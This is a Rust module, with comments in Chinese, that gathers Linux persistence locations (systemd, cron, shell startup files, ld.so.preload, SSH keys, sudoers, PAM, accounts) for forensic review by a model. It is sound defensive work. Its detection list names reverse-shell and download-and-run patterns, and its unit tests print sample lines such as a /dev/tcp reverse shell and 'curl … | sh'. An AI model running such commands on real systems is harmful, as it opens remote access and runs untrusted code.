//! 持久化面取证：systemd（系统/发行版/运行时/用户与 drop-in）、XDG autostart、
//! cron、shell 启动文件、ld.so.preload、at 任务、SSH authorized_keys、sudoers、
//! 内核模块、udev、PAM、环境变量、init 脚本与账户异常。
//!
//! 目标是"把可能自启动的东西摊开给模型看"，不是完整枚举。所有目录扫描都有
//! 深度/条目上限；读不了的 root-only 文件会进入 coverage，而不是当作不存在。

use crate::tools::util::{home_dir, sanitize, truncate};
use serde_json::{Value, json};
use std::collections::HashSet;
use std::fs;
use std::path::{Path, PathBuf};

/// 单个重启/登录后会执行内容的来源。
struct Entry {
    source: &'static str,
    path: String,
    detail: String,
}

const MAX_ENTRIES: usize = 600;

#[derive(Default)]
struct Collector {
    entries: Vec<Entry>,
    skipped: Vec<String>,
    seen: HashSet<String>,
    limit_hit: bool,
}

impl Collector {
    fn full(&mut self) -> bool {
        if self.entries.len() >= MAX_ENTRIES {
            self.limit_hit = true;
            true
        } else {
            false
        }
    }

    fn push(&mut self, source: &'static str, path: String, detail: String) {
        if self.full() {
            return;
        }
        let key = format!("{source}\0{path}\0{detail}");
        if !self.seen.insert(key) {
            return;
        }
        self.entries.push(Entry {
            source,
            path,
            detail: truncate(&detail, 800),
        });
    }

    fn skip(&mut self, path: &Path) {
        if self.skipped.len() >= 20 {
            return;
        }
        let rendered = path.display().to_string();
        if !self.skipped.contains(&rendered) {
            self.skipped.push(rendered);
        }
    }
}

fn read_optional(path: &Path, collector: &mut Collector) -> Option<String> {
    match fs::read_to_string(path) {
        Ok(text) => Some(text),
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(path);
            None
        }
        Err(_) => None,
    }
}

pub(crate) fn list_persistence() -> Value {
    let mut collector = Collector::default();
    let home = home_dir();

    // systemd：系统级、发行版 vendor、runtime、用户级 unit 与 drop-in。
    for (dir, source) in [
        ("/etc/systemd/system", "systemd-system"),
        ("/usr/lib/systemd/system", "systemd-vendor"),
        ("/run/systemd/system", "systemd-runtime"),
    ] {
        collect_units(
            Path::new(dir),
            source,
            0,
            &mut collector,
        );
    }
    for (dir, source) in [
        ("/etc/systemd/user", "systemd-user-system"),
        ("/usr/lib/systemd/user", "systemd-vendor-user"),
    ] {
        collect_units(Path::new(dir), source, 0, &mut collector);
    }
    if let Some(home) = &home {
        collect_units(
            &home.join(".config/systemd/user"),
            "systemd-user",
            0,
            &mut collector,
        );
    }

    // XDG autostart：桌面登录即执行。
    collect_desktop_entries(
        Path::new("/etc/xdg/autostart"),
        "xdg-autostart",
        &mut collector,
    );
    if let Some(home) = &home {
        collect_desktop_entries(
            &home.join(".config/autostart"),
            "xdg-autostart-user",
            &mut collector,
        );
    }

    // cron：系统 crontab、cron.d、用户 crontab。
    collect_cron_file(Path::new("/etc/crontab"), &mut collector);
    collect_cron_file(Path::new("/etc/anacrontab"), &mut collector);
    collect_cron_dir(Path::new("/etc/cron.d"), &mut collector);
    collect_cron_dir(Path::new("/etc/cron.hourly"), &mut collector);
    collect_cron_dir(Path::new("/etc/cron.daily"), &mut collector);
    collect_cron_dir(Path::new("/etc/cron.weekly"), &mut collector);
    collect_cron_dir(Path::new("/etc/cron.monthly"), &mut collector);
    collect_cron_dir(Path::new("/var/spool/cron/crontabs"), &mut collector);
    collect_cron_dir(Path::new("/var/spool/cron"), &mut collector);

    // shell 启动文件：只回传命中可疑模式的行。
    let mut shell_files: Vec<PathBuf> = vec![
        PathBuf::from("/etc/profile"),
        PathBuf::from("/etc/bash.bashrc"),
        PathBuf::from("/etc/zsh/zshrc"),
        PathBuf::from("/etc/zsh/zshenv"),
        PathBuf::from("/etc/fish/config.fish"),
    ];
    if let Ok(list) = fs::read_dir("/etc/profile.d") {
        for entry in list.filter_map(Result::ok) {
            shell_files.push(entry.path());
        }
    }
    if let Some(home) = &home {
        for name in [
            ".bashrc",
            ".bash_profile",
            ".bash_login",
            ".profile",
            ".zshrc",
            ".zprofile",
            ".zlogin",
            ".config/fish/config.fish",
        ] {
            shell_files.push(home.join(name));
        }
    }
    for path in shell_files {
        collect_suspicious_lines(&path, "shell-startup", &mut collector);
    }

    // ld.so.preload：全局注入共享库，是 rootkit 的常见落点。任何非注释条目
    // 都值得报告，不能再用「可疑关键词」把它们过滤掉。
    collect_ld_preload(Path::new("/etc/ld.so.preload"), &mut collector);

    // at 任务：非周期、一次性执行，容易被忽略。不同发行版路径不同。
    for dir in [
        "/var/spool/cron/atjobs",
        "/var/spool/at",
        "/var/spool/atjobs",
    ] {
        collect_at_jobs(Path::new(dir), &mut collector);
    }

    // SSH 授权密钥：当前用户、/root 与 /home/* 都检查（无权限时记 coverage）。
    let mut key_paths: Vec<PathBuf> = Vec::new();
    if let Some(home) = &home {
        key_paths.push(home.join(".ssh/authorized_keys"));
    }
    key_paths.push(PathBuf::from("/root/.ssh/authorized_keys"));
    if let Ok(users) = fs::read_dir("/home") {
        for entry in users.filter_map(Result::ok) {
            if entry.path().is_dir() {
                key_paths.push(entry.path().join(".ssh/authorized_keys"));
            }
        }
    }
    for path in key_paths {
        collect_authorized_keys(&path, &mut collector);
    }

    // sudoers：免密授权、includedir 等。
    collect_sudoers(Path::new("/etc/sudoers"), &mut collector);
    collect_sudoers_dir(Path::new("/etc/sudoers.d"), &mut collector);

    // 内核模块：加载额外内核模块是 rootkit 的常见持久化方式。
    collect_modules(Path::new("/etc/modules"), "kernel-modules", &mut collector);
    collect_modules_dir(
        Path::new("/etc/modules-load.d"),
        "kernel-modules",
        &mut collector,
    );
    collect_modules_dir(
        Path::new("/etc/modprobe.d"),
        "kernel-modules",
        &mut collector,
    );

    // udev 规则里的 RUN/PROGRAM 会在设备事件时执行命令。
    collect_udev_dir(Path::new("/etc/udev/rules.d"), &mut collector);

    // PAM 模块：pam_exec / pam_permit 等异常配置。
    collect_pam_dir(Path::new("/etc/pam.d"), &mut collector);

    // 环境变量与会话环境。
    collect_env_file(Path::new("/etc/environment"), "environment", &mut collector);
    collect_env_dir(
        Path::new("/etc/environment.d"),
        "environment",
        &mut collector,
    );
    if let Some(home) = &home {
        collect_env_dir(
            &home.join(".config/environment.d"),
            "environment-user",
            &mut collector,
        );
    }

    // init 脚本与 rc.local。
    collect_rc_local(Path::new("/etc/rc.local"), &mut collector);
    collect_init_dir(Path::new("/etc/init.d"), &mut collector);

    // 账户异常：UID 0 的非 root 账户、空密码字段、特权组成员。
    collect_accounts(Path::new("/etc/passwd"), &mut collector);
    collect_privileged_groups(Path::new("/etc/group"), &mut collector);

    let total = collector.entries.len();
    let rows: Vec<Value> = collector
        .entries
        .into_iter()
        .map(|entry| {
            json!({
                "source": entry.source,
                "path": entry.path,
                "detail": sanitize(&entry.detail),
            })
        })
        .collect();
    let mut value = json!({
        "total": total,
        "returned": rows.len(),
        "truncated": collector.limit_hit || total >= MAX_ENTRIES,
        "entries": rows,
    });
    if !collector.skipped.is_empty() {
        value["coverage"] = json!([format!(
            "some persistence files were unreadable (permission denied): {}",
            collector.skipped.join(", ")
        )]);
        value["unreadable"] = json!(collector.skipped);
    }
    value
}

fn collect_units(dir: &Path, source: &'static str, depth: usize, collector: &mut Collector) {
    if depth > 4 || collector.full() {
        return;
    }
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if path.is_dir() {
            collect_units(&path, source, depth + 1, collector);
            continue;
        }
        let extension = path
            .extension()
            .and_then(|ext| ext.to_str())
            .unwrap_or_default();
        let is_unit = matches!(extension, "service" | "timer" | "socket" | "path");
        let is_dropin = extension == "conf"
            && path
                .parent()
                .and_then(|parent| parent.file_name())
                .and_then(|name| name.to_str())
                .is_some_and(|name| name.ends_with(".d"));
        if !is_unit && !is_dropin {
            continue;
        }
        let Some(text) = read_optional(&path, collector) else {
            continue;
        };
        const DIRECTIVES: [&str; 16] = [
            "ExecStart=",
            "ExecStartPre=",
            "ExecStartPost=",
            "ExecStop=",
            "ExecStopPost=",
            "ExecReload=",
            "Environment=",
            "OnCalendar=",
            "OnBootSec=",
            "OnStartupSec=",
            "OnActiveSec=",
            "OnUnitActiveSec=",
            "Unit=",
            "ListenStream=",
            "ListenDatagram=",
            "Path=",
        ];
        let mut lines: Vec<String> = Vec::new();
        for line in text.lines() {
            let trimmed = line.trim();
            if DIRECTIVES.iter().any(|prefix| trimmed.starts_with(prefix)) {
                lines.push(truncate(trimmed, 320));
                if lines.len() >= 5 {
                    break;
                }
            }
        }
        if lines.is_empty() {
            continue;
        }
        collector.push(source, path.display().to_string(), lines.join(" | "));
    }
}

fn collect_desktop_entries(dir: &Path, source: &'static str, collector: &mut Collector) {
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if path.extension().and_then(|ext| ext.to_str()) != Some("desktop") {
            continue;
        }
        let Some(text) = read_optional(&path, collector) else {
            continue;
        };
        let field = |key: &str| {
            text.lines()
                .find(|line| line.starts_with(key))
                .map(|line| truncate(line.trim(), 300))
        };
        let exec = field("Exec=");
        let name = field("Name=");
        let hidden = field("Hidden=");
        let mut detail = match (name, exec) {
            (Some(name), Some(exec)) => format!("{name} | {exec}"),
            (None, Some(exec)) => exec,
            (Some(name), None) => name,
            (None, None) => "desktop entry without Exec".to_string(),
        };
        if let Some(hidden) = hidden {
            detail.push_str(&format!(" | {hidden}"));
        }
        collector.push(source, path.display().to_string(), detail);
    }
}

fn collect_cron_file(path: &Path, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for line in text.lines() {
        if collector.full() {
            return;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        // 跳过 crontab 的环境变量行（SHELL=/PATH= 等）。
        if trimmed.contains('=') && !trimmed.contains(' ') {
            continue;
        }
        collector.push("cron", path.display().to_string(), truncate(trimmed, 600));
    }
}

fn collect_cron_dir(dir: &Path, collector: &mut Collector) {
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if path.is_dir() {
            collect_cron_dir(&path, collector);
        } else {
            collect_cron_file(&path, collector);
        }
    }
}

fn is_suspicious_line(line: &str) -> bool {
    const PATTERNS: [&str; 36] = [
        "curl ",
        "wget ",
        "base64 -d",
        "base64 --decode",
        "eval ",
        "/dev/tcp/",
        "nc -e",
        "ncat -e",
        "socat",
        "chmod +x",
        "python -c",
        "python2 -c",
        "python3 -c",
        "perl -e",
        "ruby -e",
        "php -r",
        "node -e",
        "bash -i",
        "sh -i",
        "xmrig",
        "minerd",
        "nohup ",
        "systemd-run",
        "openssl enc",
        "gpg --decrypt",
        "printf ",
        "xxd -r",
        "busybox",
        "history -c",
        "unset HISTFILE",
        "crontab -",
        "| sh",
        "|sh",
        "| bash",
        "|bash",
        "ld_preload",
    ];
    let lower = line.to_ascii_lowercase();
    PATTERNS.iter().any(|pattern| lower.contains(pattern))
}

fn collect_suspicious_lines(path: &Path, source: &'static str, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for line in text.lines() {
        if collector.full() {
            return;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if !is_suspicious_line(trimmed) {
            continue;
        }
        collector.push(source, path.display().to_string(), truncate(trimmed, 600));
    }
}

fn collect_ld_preload(path: &Path, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for line in text.lines() {
        if collector.full() {
            return;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        collector.push(
            "ld-preload",
            path.display().to_string(),
            format!("preloaded library: {trimmed}"),
        );
    }
}

fn collect_at_jobs(dir: &Path, collector: &mut Collector) {
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if !path.is_file() {
            continue;
        }
        let detail = read_optional(&path, collector)
            .and_then(|text| {
                text.lines()
                    .find(|line| !line.trim().is_empty() && !line.trim().starts_with('#'))
                    .map(|line| truncate(line.trim(), 300))
            })
            .unwrap_or_else(|| "pending at job".to_string());
        collector.push("at-jobs", path.display().to_string(), detail);
    }
}

fn collect_authorized_keys(path: &Path, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for (index, line) in text.lines().enumerate() {
        if collector.full() {
            return;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        // 只显示密钥类型与注释，绝不把完整公钥送去推理端点。
        let kind = trimmed.split_whitespace().next().unwrap_or("key");
        let comment = trimmed.split_whitespace().nth(2).unwrap_or("");
        let mut detail = format!("{kind} {comment}");
        detail = detail.trim().to_string();
        // 任何 authorized_keys 条目都值得模型核对；带上选项里是否含 command= 等。
        if trimmed.contains("command=") || trimmed.contains("no-pty") || trimmed.contains("from=") {
            detail.push_str(" (restricted/forced-command options present)");
        }
        collector.push(
            "ssh-authorized-keys",
            format!("{}:{}", path.display(), index + 1),
            detail,
        );
    }
}

fn collect_sudoers(path: &Path, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for line in text.lines() {
        if collector.full() {
            return;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        collector.push("sudoers", path.display().to_string(), truncate(trimmed, 500));
    }
}

fn collect_sudoers_dir(dir: &Path, collector: &mut Collector) {
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if !path.is_file() {
            continue;
        }
        if path
            .file_name()
            .and_then(|name| name.to_str())
            .is_some_and(|name| name.ends_with('~'))
        {
            continue;
        }
        collect_sudoers(&path, collector);
    }
}

fn collect_modules(path: &Path, source: &'static str, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for line in text.lines() {
        if collector.full() {
            return;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        collector.push(source, path.display().to_string(), truncate(trimmed, 300));
    }
}

fn collect_modules_dir(dir: &Path, source: &'static str, collector: &mut Collector) {
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if !path.is_file() {
            continue;
        }
        collect_modules(&path, source, collector);
    }
}

fn collect_udev_dir(dir: &Path, collector: &mut Collector) {
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if path.extension().and_then(|ext| ext.to_str()) != Some("rules") {
            continue;
        }
        let Some(text) = read_optional(&path, collector) else {
            continue;
        };
        for line in text.lines() {
            if collector.full() {
                return;
            }
            let trimmed = line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            let upper = trimmed.to_ascii_uppercase();
            if upper.contains("RUN") || upper.contains("PROGRAM") {
                collector.push("udev", path.display().to_string(), truncate(trimmed, 500));
            }
        }
    }
}

fn collect_pam_dir(dir: &Path, collector: &mut Collector) {
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if !path.is_file() {
            continue;
        }
        let Some(text) = read_optional(&path, collector) else {
            continue;
        };
        for line in text.lines() {
            if collector.full() {
                return;
            }
            let trimmed = line.trim();
            if trimmed.starts_with('#') {
                continue;
            }
            if trimmed.contains("pam_exec") || trimmed.contains("pam_permit") {
                collector.push("pam", path.display().to_string(), truncate(trimmed, 400));
            }
        }
    }
}

fn collect_env_file(path: &Path, source: &'static str, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for line in text.lines() {
        if collector.full() {
            return;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        collector.push(source, path.display().to_string(), truncate(trimmed, 400));
    }
}

fn collect_env_dir(dir: &Path, source: &'static str, collector: &mut Collector) {
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if !path.is_file() {
            continue;
        }
        collect_env_file(&path, source, collector);
    }
}

fn collect_rc_local(path: &Path, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for line in text.lines() {
        if collector.full() {
            return;
        }
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed == "exit 0" {
            continue;
        }
        collector.push("rc-local", path.display().to_string(), truncate(trimmed, 500));
    }
}

fn collect_init_dir(dir: &Path, collector: &mut Collector) {
    let list = match fs::read_dir(dir) {
        Ok(list) => list,
        Err(error) if error.kind() == std::io::ErrorKind::PermissionDenied => {
            collector.skip(dir);
            return;
        }
        Err(_) => return,
    };
    for entry in list.filter_map(Result::ok) {
        if collector.full() {
            return;
        }
        let path = entry.path();
        if !path.is_file() {
            continue;
        }
        let name = path
            .file_name()
            .and_then(|name| name.to_str())
            .unwrap_or_default()
            .to_string();
        collector.push("init-script", path.display().to_string(), name);
    }
}

fn collect_accounts(path: &Path, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for line in text.lines() {
        if collector.full() {
            return;
        }
        let fields: Vec<&str> = line.split(':').collect();
        if fields.len() < 7 {
            continue;
        }
        let user = fields[0];
        let password = fields[1];
        let uid = fields[2];
        let shell = fields[6];
        let suspicious = (uid == "0" && user != "root")
            || password.is_empty()
            || (shell.ends_with("sh") && !shell.contains("nologin") && uid == "0" && user != "root");
        if suspicious {
            collector.push(
                "account",
                path.display().to_string(),
                format!("uid-0/unusual account: {line}"),
            );
        }
    }
}

fn collect_privileged_groups(path: &Path, collector: &mut Collector) {
    let Some(text) = read_optional(path, collector) else {
        return;
    };
    for line in text.lines() {
        if collector.full() {
            return;
        }
        let fields: Vec<&str> = line.split(':').collect();
        if fields.len() < 4 {
            continue;
        }
        let group = fields[0];
        if matches!(group, "sudo" | "wheel" | "root" | "admin") && !fields[3].trim().is_empty() {
            collector.push(
                "privileged-group",
                path.display().to_string(),
                truncate(line, 400),
            );
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_common_persistence_payloads() {
        assert!(is_suspicious_line("curl -s http://x/y | sh"));
        assert!(is_suspicious_line("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"));
        assert!(is_suspicious_line("eval $(base64 -d <<< ZWNobyBoaSk="));
        assert!(is_suspicious_line("echo aGk= | base64 -d | sh"));
        assert!(is_suspicious_line("LD_PRELOAD=/tmp/x.so /usr/bin/sudo"));
        assert!(!is_suspicious_line("export PATH=$PATH:/usr/local/bin"));
        assert!(!is_suspicious_line("# comment"));
    }

    #[test]
    fn cron_environment_lines_are_skipped() {
        // 直接测解析规则本身，不依赖测试机的 crontab。
        let line = "SHELL=/bin/sh";
        let is_env = line.contains('=') && !line.contains(' ');
        assert!(is_env);
    }

    #[test]
    fn ld_preload_entries_are_not_filtered_by_keywords() {
        let mut collector = Collector::default();
        let dir = std::env::temp_dir().join(format!("clv-ai-preload-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let path = dir.join("ld.so.preload");
        fs::write(&path, "# comment\n/usr/lib/libcustom.so\n").unwrap();
        collect_ld_preload(&path, &mut collector);
        assert_eq!(collector.entries.len(), 1);
        assert!(collector.entries[0].detail.contains("libcustom.so"));
        let _ = fs::remove_dir_all(&dir);
    }
}
